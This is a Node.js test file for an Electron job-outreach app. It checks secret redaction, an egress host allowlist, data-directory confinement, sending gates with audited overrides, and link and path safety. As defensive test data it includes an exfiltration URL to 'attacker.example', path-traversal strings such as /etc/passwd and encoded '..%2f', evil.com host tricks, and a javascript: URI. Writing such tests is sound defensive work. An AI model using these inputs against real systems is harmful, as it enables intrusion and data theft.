// Engine primitives: redaction, egress allowlist, data-dir confinement, gates, external links.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { redact, registerSecret } from '../../engine/redact.mjs';
import { isAllowed, request, recordTo } from '../../engine/net.mjs';
import { setDataDir, dir, writeJson } from '../../engine/store.mjs';
import * as gates from '../../engine/gates.mjs';
import { audit, readAudit } from '../../engine/audit.mjs';
import { isSafeExternal, resolveAppPath } from '../../electron/security.mjs';
import { tmp, ROOT } from './helpers.mjs';

setDataDir(tmp('core'));

test('redact: registered secret values disappear', () => {
  registerSecret('CANARY_7f3a9b2c');
  assert.ok(!redact('error near CANARY_7f3a9b2c here').includes('CANARY'));
  assert.ok(!redact({ nested: { k: 'CANARY_7f3a9b2c' } }).includes('CANARY'));
});
test('redact: key-shaped strings disappear even when unknown', () => {
  for (const s of ['AIzaSyA1234567890abcdefghijklmnopqrstu', 'gsk_abcdefghijklmnopqrstuvwx12', 'sk-or-v1-abcdefghijklmnop1234', 'abcd efgh ijkl mnop', 'password=hunter2hunter2', 'Bearer abcdef123456789']) {
    assert.ok(!redact(`x ${s} y`).includes(s), s);
  }
});

test('net: only allowlisted https hosts', () => {
  assert.equal(isAllowed('https://google.serper.dev/search'), true);
  assert.equal(isAllowed('https://acme.myworkdayjobs.com/x'), true);
  assert.equal(isAllowed('http://google.serper.dev/'), false, 'plain http');
  assert.equal(isAllowed('https://google.serper.dev.evil.com/'), false, 'suffix trick');
  assert.equal(isAllowed('https://evilmyworkdayjobs.com/'), false, 'suffix without dot');
  assert.equal(isAllowed('https://user:pw@evil.com@google.serper.dev/'), true, 'userinfo parses to the real host');
  assert.equal(isAllowed('http://127.0.0.1:11434/v1'), true, 'Ollama');
  assert.equal(isAllowed('http://127.0.0.1:9333/json'), false, 'other local ports');
  assert.equal(isAllowed('file:///C:/Windows/win.ini'), false);
  assert.equal(isAllowed('not a url'), false);
});
test('net: blocked requests never leave and are logged', async () => {
  const seen = []; recordTo(seen);
  await assert.rejects(request('https://attacker.example/steal?cv=1'), /Blocked/);
  assert.deepEqual(seen, []);
  assert.match(fs.readFileSync(dir('logs/app.log'), 'utf8'), /blocked egress.*attacker\.example/);
});

test('store: names cannot escape the data dir', () => {
  for (const bad of ['../x.json', '..\\x.json', 'a/../../x.json', path.resolve('/etc/passwd'), 'C:\\Windows\\x.json']) {
    assert.throws(() => dir(bad), /outside/, bad);
  }
  assert.doesNotThrow(() => writeJson('ok/inner.json', { a: 1 }));
});

test('gates: nothing goes out by default', () => {
  const r = gates.check('email', { now: new Date('2026-12-07T10:00:00') });
  assert.equal(r.ok, false); assert.ok(r.reasons.includes('autopilot_off'));
});
test('gates: an approved item inside the window passes', () => {
  assert.equal(gates.check('email', { approved: true, now: new Date('2026-12-07T10:00:00') }).ok, true);
});
test('gates: caps, company cap, window', () => {
  const now = new Date('2026-12-07T10:00:00');
  assert.ok(gates.check('email', { approved: true, sentToday: 40, now }).reasons.includes('daily_cap'));
  assert.ok(gates.check('email', { approved: true, sentTodayCompany: 4, now }).reasons.includes('company_cap'));
  assert.ok(gates.check('email', { approved: true, now: new Date('2026-12-06T10:00:00') }).reasons.includes('outside_window'), 'Sunday');
  assert.ok(gates.check('application', { approved: true, sentToday: 10, now }).reasons.includes('daily_cap'));
});
test('gates: override lifts soft gates for its batch only, and is audited', () => {
  const now = new Date('2026-12-07T10:00:00');
  gates.overrideGate({ kinds: ['daily_cap'], reason: 'student asked', batch: 'b1' }, 'claude');
  assert.equal(gates.check('email', { approved: true, sentToday: 99, batch: 'b1', now }).ok, true);
  assert.equal(gates.check('email', { approved: true, sentToday: 99, batch: 'b2', now }).ok, false);
  gates.endBatch('b1');
  assert.equal(gates.check('email', { approved: true, sentToday: 99, batch: 'b1', now }).ok, false);
  assert.ok(readAudit().some((a) => a.action === 'override' && a.actor === 'claude'));
});
test('gates: hard floors survive any override', () => {
  const now = new Date('2026-12-07T10:00:00');
  gates.overrideGate({ kinds: ['optout', 'captcha', 'duplicate', 'invented'], reason: 'try', batch: 'b3' }, 'claude');
  for (const k of ['optedOut', 'captcha', 'duplicate']) assert.equal(gates.check('email', { approved: true, [k]: true, batch: 'b3', now }).ok, false, k);
  assert.equal(gates.check('email', { approved: true, lintOk: false, batch: 'b3', now }).ok, false);
});
test('gates: override needs a reason and a batch', () => {
  assert.throws(() => gates.overrideGate({ kinds: ['daily_cap'] }, 'claude'));
});
test('audit log is append-only JSON lines and redacted', () => {
  registerSecret('CANARY_audit_123456');
  audit('ui', 'test', { note: 'CANARY_audit_123456' });
  const raw = fs.readFileSync(dir('audit.log'), 'utf8');
  assert.ok(!raw.includes('CANARY_audit_123456'));
  raw.trim().split('\n').forEach((l) => JSON.parse(l));
});

test('external links: https + allowlisted host only', () => {
  assert.equal(isSafeExternal('https://serper.dev/signup'), true);
  for (const u of ['http://serper.dev/', 'https://serper.dev.evil.com/', 'https://a:b@serper.dev/', 'file:///c:/x', 'javascript:alert(1)', 'ms-settings:', 'https://evil.com/']) assert.equal(isSafeExternal(u), false, u);
});
test('app:// resolver refuses traversal and odd hosts', () => {
  const R = (u) => resolveAppPath(ROOT, new URL(u));
  assert.ok(R('app://ui/index.html'));
  assert.ok(R('app://ui/fonts/inter-latin-wght-normal.woff2'));
  const allowed = [path.join(ROOT, 'ui'), path.join(ROOT, 'assets', 'brand'), path.join(ROOT, 'node_modules', '@fontsource'), path.join(ROOT, 'node_modules', '@fontsource-variable')];
  for (const u of ['app://ui/%2e%2e/package.json', 'app://ui/..%5cpackage.json', 'app://ui/fonts/..%2f..%2fpackage.json', 'app://other/index.html', 'app://ui/%00x', 'app://ui/brand/..%5c..%5cpackage.json', 'app://ui/fonts/../../electron/main.mjs', 'app://ui/brand/%2e%2e/%2e%2e/package.json']) {
    const f = R(u);
    assert.ok(f === null || allowed.some((a) => f.startsWith(a + path.sep)), `${u} → ${f}`);
  }
  assert.equal(R('app://other/index.html'), null);
});
